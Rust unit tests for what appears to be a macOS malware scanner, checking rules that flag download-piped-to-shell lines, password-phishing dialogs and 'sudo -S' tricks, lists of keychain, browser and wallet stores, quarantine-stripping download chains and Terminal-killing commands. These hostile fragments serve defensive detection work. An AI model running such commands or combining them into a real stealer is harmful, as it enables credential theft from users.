        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-partway", total_len);
        write_at(&path, 0, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);

        // Shrink the file out from under the already-loaded context:
        // `file_len` still claims the original size, so `for_each_window`
        // reads the marker fine from `content` but then fails once it needs
        // a chunk past the (now-real) end of the file.
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(8)
            .unwrap();

        let rule = SuspiciousStringsRule;
        let sig = rule
            .evaluate(&ctx)
            .expect("a hit found before the failure keeps the rule applicable")
            .expect("the marker at offset 0 must still be reported");
        assert!(sig.description.contains("TCC permissions database"));
        assert!(
            !rule.covers_truncation(&ctx),
            "a failed stream must not claim coverage"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn continued_line_straddling_a_stream_chunk_boundary_is_found() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("continuation-straddle", total_len);
        let boundary = 9 * STREAM_CHUNK as u64;
        write_at(
            &path,
            boundary - 12,
            b"\ncurl -fsSL http://x \\\n  | bash\n",
        );

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let sig = SuspiciousStringsRule
            .evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("continued pattern across a window boundary should be found");
        assert!(sig.description.contains("download piped to a shell"));

        let _ = std::fs::remove_file(&path);
    }

    /// A stream that fails with only a name found in a binary prefix could
    /// have hidden a pattern: NotApplicable, not a clean verdict (§10/§11.8).
    #[test]
    fn failed_stream_with_only_binary_names_is_not_applicable() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-binary-names", total_len);
        write_at(&path, 0, &[0x9D; 600]);
        write_at(&path, 600, b"\0dlopen\0");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(1024)
            .unwrap();

        let rule = SuspiciousStringsRule;
        assert!(matches!(
            rule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        assert!(!rule.covers_truncation(&ctx));

        let _ = std::fs::remove_file(&path);
    }

    /// A bounded marker ending exactly at a truncated capture's cut is
    /// inconclusive — the byte that would decide it (`| sh` vs. `| shasum`)
    /// was never read — so it must not match; the same bytes, known to be
    /// the whole content, are a real end of input and do match (§10/§11.8).
    #[test]
    fn bounded_marker_at_a_non_streamable_truncated_cut_is_not_matched() {
        let content = b"#!/bin/sh\nhttp://x | sh".to_vec();

        let truncated = ScanContext::from_embedded_bytes("x.pkg!payload", content.clone(), true);
        assert!(
            SuspiciousStringsRule
                .evaluate(&truncated)
                .expect("rule should be applicable")
                .is_none(),
            "a marker ending exactly at an unstreamable truncated cut must not match"
        );

        let whole = ScanContext::from_embedded_bytes("x.pkg!payload", content, false);
        SuspiciousStringsRule
            .evaluate(&whole)
            .expect("rule should be applicable")
            .expect("the same bytes, not truncated, are a real end of input");
    }

    /// Embedded content has no file behind it, so it can never be streamed.
    #[test]
    fn embedded_truncated_content_does_not_cover_truncation() {
        let ctx = ScanContext::from_embedded_bytes("x.pkg!Scripts/preinstall", vec![1, 2, 3], true);
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }

    /// A context that looks file-backed but has no actual file handle (the
    /// shape of a failed open) must not claim coverage — every
    /// streamed byte past `content` would in fact be unreachable (§5.2,
    /// #45).
    #[test]
    fn file_backed_without_a_handle_does_not_cover_truncation() {
        let ctx = crate::engine::context::ScanContext {
            path: "app".into(),
            content: Some(b"benign".to_vec()),
            truncated: true,
            file_len: Some(6),
            ..Default::default()
        };
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }

    /// Dense edges on one newline-free stretch stop at the budget, and what
    /// a scan spends is left charged for the next (#464, #492).
    #[test]
    fn cut_line_budget() {
        let raw = vec![b'a'; 1 << 20];
        let spans: Vec<_> = (0..raw.len()).step_by(64).map(|s| s..s + 32).collect();
        let mut budget = CUT_LINE_BUDGET;
        assert!(!scan_cut_lines(&raw, &spans, &mut budget, &mut Hits::new()));
        let mut budget = CUT_LINE_BUDGET;
        assert!(scan_cut_lines(
            &raw,
            &spans[..100],
            &mut budget,
            &mut Hits::new()
        ));
        assert!(budget < CUT_LINE_BUDGET);
    }
}

mod credential_phish {
    use crate::engine::context::{MAX_CONTENT_BYTES, STREAM_CHUNK};
    use crate::rules::text::credential_phish::CredentialPhishRule;
    use crate::test_support::{sparse_temp_file, write_at, write_temp_file};
    use crate::{MatchedSignal, Rule, RuleOutcome, ScanContext};

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        CredentialPhishRule.evaluate(&ctx).expect("applicable")
    }

    const TARGETS: &str = "~/Library/Keychains/login.keychain-db Chrome Safe Storage";

    fn hit(trait_text: &str) -> bool {
        eval("x.sh", format!("{trait_text}\n{TARGETS}\n").as_bytes()).is_some()
    }

    /// Each phish trait fires with two groups.
    #[test]
    fn each_trait_fires() {
        assert!(hit("display dialog \"Password\" with hidden answer"));
        assert!(hit("dscl . authonly $U $P"));
        assert!(hit("dscl . -authonly $U $P"));
        assert!(hit("dscl /Local/Default -authonly $U $P"));
        assert!(hit("echo \"$PW\" | sudo -S true"));
        assert!(hit("echo $PW|sudo  -S -p '' ls"));
        assert!(hit("echo \"$PW\" | sudo -k -S true"));
        assert!(hit("echo \"$PW\" | sudo -p '' -S true"));
        assert!(hit("echo \"$PW\" | sudo -E -S true"));
        assert!(hit("echo \"$PW\" | sudo -kS true"));
    }

    /// `/Search` and other near misses are not phish traits.
    #[test]
    fn near_misses_do_not_fire() {
        assert!(!hit("dscl /Search -authonly $U $P"));
        assert!(!hit("dscl . read /Users/x"));
        assert!(!hit("echo hi | sudo ls"));
        assert!(!hit("echo hi\nsudo -S x"));
        assert!(!hit(&format!("echo {} | sudo -S x", "a".repeat(60))));
        assert!(!hit("hidden answer without the lead"));
        assert!(!hit("echo pw | sudo -k true"));
        assert!(!hit("echo pw | sudo ls -S"));
        assert!(!hit("echo pw | sudo --stdin x"));
        assert!(!hit(&format!("echo pw | sudo{}-S x", " ".repeat(40))));
    }

    /// `dscl` and `echo` must start a word.
    #[test]
    fn trait_word_boundary() {
        assert!(!hit("mecho pw | sudo -S x"));
        assert!(!hit("xdscl . authonly u p"));
        assert!(hit("(echo pw | sudo -S x)"));
    }

    /// One target group, or targets without a trait, is not enough.
    #[test]
    fn needs_two_groups() {
        let phish = "display dialog \"x\" with hidden answer\n";
        let one = format!("{phish}login.keychain\ndump-keychain\n");
        let two = format!("{phish}login.keychain\nlogins.json\n");
        assert!(eval("x.sh", one.as_bytes()).is_none());
        assert!(eval("x.sh", two.as_bytes()).is_some());
        assert!(eval("x.sh", TARGETS.as_bytes()).is_none());
    }

    /// Every group counts, and a match weighs exactly the Notify threshold.
    #[test]
    fn every_group_counts() {
        for (a, b) in [
            ("find-generic-password", "key4.db"),
            ("nkbihfbeogaejgnflmanmhepkdgfifhl", "Telegram Desktop/tdata"),
            ("Exodus/exodus.wallet", "NoteStore.sqlite"),
            ("Ledger Live", "cookies.sqlite"),
        ] {
            let body = format!("with hidden answer\n{a}\n{b}\n");
            let sig = eval("x.sh", body.as_bytes()).expect(a);
            assert_eq!(sig.weight, crate::model::MEDIUM_SCORE_THRESHOLD);
            assert_eq!(sig.id, "credential-phish");
        }
    }

    /// `tdata/` inside a longer word is not the Telegram store.
    #[test]
    fn tdata_needs_boundary() {
        let phish = "with hidden answer\nlogin.keychain\n";
        assert!(eval("x.sh", format!("{phish}metadata/x\n").as_bytes()).is_none());
        assert!(eval("x.sh", format!("{phish}/tdata/x\n").as_bytes()).is_some());
    }

    /// Plain strings in a binary count, unlike `suspicious-strings` names.
    #[test]
    fn binary_strings_count() {
        let mut body = vec![0x9Du8; 600];
        body.extend_from_slice(b"\0with hidden answer\0login.keychain\0logins.json\0");
        assert!(eval("x.bin", &body).is_some());
    }

    /// Signed by Apple itself: excluded; any other result still reports.
    #[test]
    fn apple_signed_excluded() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        for (exit, fires) in [(Some(0), false), (Some(3), true), (None, true)] {
            let path = write_temp_file("phish-apple", body.as_bytes());
            let ctx = ScanContext::load(&path);
            let _ = std::fs::remove_file(&path);
            ctx.apple_own_cache.set(exit).unwrap();
            let got = CredentialPhishRule.evaluate(&ctx).unwrap();
            assert_eq!(got.is_some(), fires, "{exit:?}");
        }
    }

    /// A file marked restricted is skipped by each text rule exactly when SIP
    /// is on (#482).
    #[test]
    fn restricted_gate() {
        use crate::rules::{
            CredentialStoresRule, QuarantineStripRule, SuspiciousStringsRule, TerminalKillRule,
        };
        let fx = |n: &str| std::fs::read(format!("fixtures/suspicious/{n}")).unwrap();
        let phish = format!("with hidden answer\n{TARGETS}\n").into_bytes();
        let cases: [(&dyn Rule, Vec<u8>); 5] = [
            (&CredentialPhishRule, phish),
            (&CredentialStoresRule, fx("stealer/stealer_store_upload.sh")),
            (&TerminalKillRule, fx("dropper/dropper_terminal_kill.sh")),
            (
                &SuspiciousStringsRule,
                fx("dropper/dropper_curl_pipe_osascript.sh"),
            ),
            (
                &QuarantineStripRule,
                fx("dropper/dropper_quarantine_strip_noargs.sh"),
            ),
        ];
        let sip = crate::rules::helpers::sip::sip_enabled();
        for (rule, body) in cases {
            let path = write_temp_file("phish-gate", &body);
            for restricted in [false, true] {
                let ctx = ScanContext {
                    restricted,
                    ..ScanContext::load(&path)
                };
                ctx.apple_own_cache.set(Some(1)).unwrap();
                let fired = rule.evaluate(&ctx).unwrap().is_some();
                assert_eq!(fired, !(restricted && sip), "{} {restricted}", rule.id());
            }
            let _ = std::fs::remove_file(&path);
        }
    }

    /// XProtect's YARA data is SIP-restricted; with SIP on, no text rule
    /// fires on it, and a plain temp file is never restricted (#482).
    #[cfg(target_os = "macos")]
    #[test]
    fn sip_restricted_skipped() {
        let tmp = write_temp_file("phish-sip", TARGETS.as_bytes());
        assert!(!ScanContext::load(&tmp).restricted);
        let _ = std::fs::remove_file(&tmp);
        let xp = std::path::Path::new(
            "/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Resources/XPScripts.yr",
        );
        if !xp.exists() {
            return;
        }
        let ctx = ScanContext::load(xp);
        assert!(ctx.restricted);
        if crate::rules::helpers::sip::sip_protected(&ctx) {
            let ids = [
                "suspicious-strings",
                "credential-phish",
                "credential-stores",
                "terminal-kill",
            ];
            let hits = crate::engine::scan::scan_file(xp).signals;
            assert!(
                hits.iter().all(|s| !ids.contains(&s.id.as_str())),
                "{hits:?}"
            );
        }
    }

    /// An allowance too small for codesign still reports, marked incomplete.
    #[test]
    fn skipped_check_reports() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        let path = write_temp_file("phish-skip", body.as_bytes());
        let ctx = ScanContext::load_if(&path, body.len() as u64 + 10, |_| true).unwrap();
        let _ = std::fs::remove_file(&path);
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        assert!(ctx.marked_incomplete("credential-phish"));
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-phish"));
        assert!(matches!(
            CredentialPhishRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// A trait straddling a stream chunk boundary and targets past the
    /// prefix are found.
    #[test]
    fn past_prefix_straddle() {
        let path = sparse_temp_file("phish-straddle", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(
            &path,
            9 * STREAM_CHUNK as u64 - 5,
            b"\nwith hidden answer\n",
        );
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 200, b"\nlogins.json\n");
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialPhishRule.covers_truncation(&ctx));
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }

    /// Traits cut by a chunk boundary, inside the overlap, are found.
    #[test]
    fn trait_straddles_chunk() {
        for text in [
            &b"\necho \"$P\"  |  sudo -k -S true\n"[..],
            &b"\ndscl . authonly $U $P\n"[..],
        ] {
            for back in [3u64, 12] {
                let path = sparse_temp_file("phish-trait", MAX_CONTENT_BYTES as u64 + 4096);
                write_at(&path, 9 * STREAM_CHUNK as u64 - back, text);
                write_at(
                    &path,
                    MAX_CONTENT_BYTES as u64 + 100,
                    b"\nlogin.keychain\nlogins.json\n",
                );
                let ctx = ScanContext::load(&path);
                ctx.apple_own_cache.set(Some(1)).unwrap();
                assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
                let _ = std::fs::remove_file(&path);
            }
        }
    }
}

mod credential_stores {
    use crate::engine::context::MAX_CONTENT_BYTES;
    use crate::engine::evaluate::Rule;
    use crate::rules::text::credential_stores::CredentialStoresRule;
    use crate::test_support::{sparse_temp_file, write_at};
    use crate::{MatchedSignal, RuleOutcome, ScanContext};

    const THREE: &str = "login.keychain\nlogins.json\nExodus/exodus.wallet\n";

    fn eval(body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.to_vec(), false);
        CredentialStoresRule.evaluate(&ctx).expect("applicable")
    }

    /// Three groups fire at weight 10 and the description names them.
    #[test]
    fn three_groups() {
        let sig = eval(THREE.as_bytes()).expect("fires");
        assert_eq!(sig.weight, 10);
        assert!(sig
            .description
            .contains("3 groups (keychain, browser, wallet)"));
    }

    /// Two groups, or one group named twice, do not fire.
    #[test]
    fn two_groups() {
        assert!(eval(b"login.keychain\nlogins.json\n").is_none());
        assert!(eval(b"logins.json\nkey4.db\ncookies.sqlite\n").is_none());
    }

    /// With a phish trait `credential-phish` fires and this rule is silent.
    #[test]
    fn phish_wins() {
        let body = format!("with hidden answer\n{THREE}");
        assert!(eval(body.as_bytes()).is_none());
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.into_bytes(), false);
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(super::super::CredentialPhishRule
            .evaluate(&ctx)
            .unwrap()
            .is_some());
    }

    /// NUL-separated strings in a binary count.
    #[test]
    fn binary_strings() {
        assert!(eval(b"\0login.keychain\0logins.json\0Exodus/exodus.wallet\0").is_some());
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-stores"));
        assert!(matches!(
            CredentialStoresRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// Targets past the streaming prefix are found.
    #[test]
    fn past_prefix() {
        let path = sparse_temp_file("stores-prefix", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(&path, 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogins.json\n");
        write_at(
            &path,
            MAX_CONTENT_BYTES as u64 + 200,
            b"\nNoteStore.sqlite\n",
        );
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialStoresRule.covers_truncation(&ctx));
        assert!(CredentialStoresRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }
}

mod quarantine_strip_exec {
    use crate::engine::context::ScanContext;
    use crate::engine::evaluate::Rule;
    use crate::rules::helpers::text_scan::quarantine_strip_exec::MAX_TRACKED;
    use crate::rules::helpers::text_scan::quarantine_strip_exec::MAX_VARS;
    use crate::rules::text::quarantine_strip_exec::QuarantineStripRule;
    use crate::{MatchedSignal, RuleOutcome};

    const CHAIN: &str =
        "curl -o /tmp/x https://example.invalid/x && xattr -c /tmp/x && chmod +x /tmp/x && ";

    /// Unrelated absolute commands do not mark the scan incomplete.
    #[test]
    fn runs_flood() {
        let flood: String = (0..300)
            .map(|i| {
                format!(
                    "/usr/local/bin/foo-{i}\nchmod +x /usr/local/bin/foo-{i}\nxattr -c /opt/f{i}\n"
                )
            })
            .collect();
        let body = format!("curl -o /tmp/dl U\n{flood}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(QuarantineStripRule.evaluate(&ctx).unwrap().is_none());
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A dropped step could have made a stronger chain, so a weaker match
    /// found after a drop is marked incomplete; a full-strength one is not.
    #[test]
    fn cap_weaker_match() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let chain =
            |p: &str, run: &str| format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{run}\n");
        let weaker = format!(
            "{}{junk}{}",
            chain("/tmp/a", "/tmp/a"),
            chain("/tmp/b", "/tmp/b --go")
        );
        let ctx = ScanContext::from_embedded_bytes("a.sh", weaker.into_bytes(), false);
        let sig = QuarantineStripRule.evaluate(&ctx).expect("applicable");
        assert_eq!(sig.expect("fires").weight, 10);
        assert!(ctx.marked_incomplete("quarantine-strip-exec"));
        let full = format!("{junk}{}", chain("/tmp/b", "/tmp/b"));
        let ctx = ScanContext::from_embedded_bytes("b.sh", full.into_bytes(), false);
        assert_eq!(
            QuarantineStripRule.evaluate(&ctx).unwrap().unwrap().weight,
            15
        );
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// Variable names dropped for `MAX_VARS` make the scan incomplete, never
    /// clean; a chain through a tracked name still matches.
    #[test]
    fn vars_overflow() {
        let junk: String = (0..MAX_VARS).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        let fired = matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_)));
        assert!(fired || ctx.marked_incomplete("quarantine-strip-exec"));
        let ok = format!("STAGE=/tmp/h\n{junk}{tail}");
        assert!(eval("b.sh", ok.as_bytes()).is_some());
    }

    /// A script with ~100 variable names, as real stealers have, still reads
    /// complete when its chain runs with arguments (macsync-mb-06).
    #[test]
    fn many_vars_complete() {
        let junk: String = (0..100).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_))));
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A chain whose download was dropped for a cap is "could not check",
    /// not "clean"; one that survives still fires.
    #[test]
    fn cap_not_clean() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let tail = "xattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
        let first = format!("curl -o /tmp/x U\n{junk}{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", first.into_bytes(), false);
        assert!(matches!(
            QuarantineStripRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        let last = format!("{junk}curl -o /tmp/x U\n{tail}");
        assert!(eval("b.sh", last.as_bytes()).is_some());
    }

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        QuarantineStripRule.evaluate(&ctx).expect("applicable")
    }

    /// The rule reports the tier and the target.
    #[test]
    fn rule_signal() {
        let body = format!("#!/bin/sh\n{CHAIN}/tmp/x\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert_eq!(sig.id, "quarantine-strip-exec");
        assert_eq!(sig.weight, 15);
        assert!(sig.description.contains("/tmp/x"));
        assert!(sig.description.contains("no arguments"));
    }

    /// Strings scattered in a binary are not a script.
    #[test]
    fn binary_ignored() {
        let mut body = vec![0u8; 600];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A non-ASCII header comment, even one cut mid-character at the
    /// prefix end, is still script text (#508).
    #[test]
    fn non_ascii_header() {
        let body = format!(
            "#!/bin/sh\n# {}\n{CHAIN}/tmp/x\n",
            "日本語のコメント".repeat(20)
        );
        assert!(eval("x.sh", body.as_bytes()).is_some());
        let mut cut = b"#!/bin/sh\n# a".to_vec();
        while cut.len() < 511 {
            cut.extend_from_slice("é".as_bytes());
        }
        assert_eq!(cut.len(), 511);
        cut.extend_from_slice("é\n".as_bytes());
        cut.extend_from_slice(format!("{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("y.sh", &cut).is_some());
        let mut stray = format!("#!/bin/sh\n# {}", "日本語".repeat(40)).into_bytes();
        stray.push(0xE9);
        stray.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("z.sh", &stray).is_some());
    }

    /// Valid UTF-8 that is mostly control characters is still not text.
    #[test]
    fn control_prefix_ignored() {
        let mut body = "\u{1}\u{85}".repeat(150).into_bytes();
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A match in documentation is not run by anything.
    #[test]
    fn docs_ignored() {
        let body = format!("{CHAIN}/tmp/x\n");
        assert!(eval("README.md", body.as_bytes()).is_none());
    }

    /// File-controlled target text is escaped in the description.
    #[test]
    fn target_escaped() {
        let t = "'/tmp/a,b;c'";
        let body = format!("curl -o {t} U && xattr -c {t} && chmod +x {t} && {t}\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert!(sig.description.contains("/tmp/a%2Cb%3Bc"));
    }
}

mod terminal_kill {
    use crate::engine::evaluate::Rule;
    use crate::rules::text::terminal_kill::TerminalKillRule;
    use crate::ScanContext;

    fn hit(text: &str) -> bool {
        let ctx = ScanContext::from_embedded_bytes("x.sh", text.as_bytes().to_vec(), false);
        TerminalKillRule
            .evaluate(&ctx)
            .expect("applicable")
            .is_some()
    }

    /// Plain, optioned, quoted, absolute-path and AppleScript forms fire.
    #[test]
    fn forms_fire() {
        assert!(hit("killall Terminal"));
        assert!(hit("killall Terminal\n"));
        assert!(hit("pkill -9 Terminal"));
        assert!(hit("pkill -9  -KILL\tTerminal;"));
        assert!(hit("/usr/bin/killall 'Terminal'"));
        assert!(hit("do shell script \"killall Terminal\""));
        assert!(hit("x\0killall Terminal\0y"));
    }

    /// Longer names, other words and bare text do not fire.
    #[test]
    fn near_misses() {
        assert!(!hit("killall TerminalHelper"));
        assert!(!hit("killall Terminal.app"));
        assert!(!hit("killall Terminal_x"));
        assert!(!hit("mykillall Terminal"));
        assert!(!hit("my-pkill Terminal"));
        assert!(!hit("killall terminal"));
        assert!(!hit("killall Finder"));
        assert!(!hit("pkill -a -b -c Terminal"));
        assert!(!hit("pkill -123456789 Terminal"));
        assert!(!hit("killall    \n Terminal"));
        assert!(!hit("killallTerminal"));
        assert!(!hit("open -a Terminal"));
        assert!(!hit("Terminal"));
    }
}
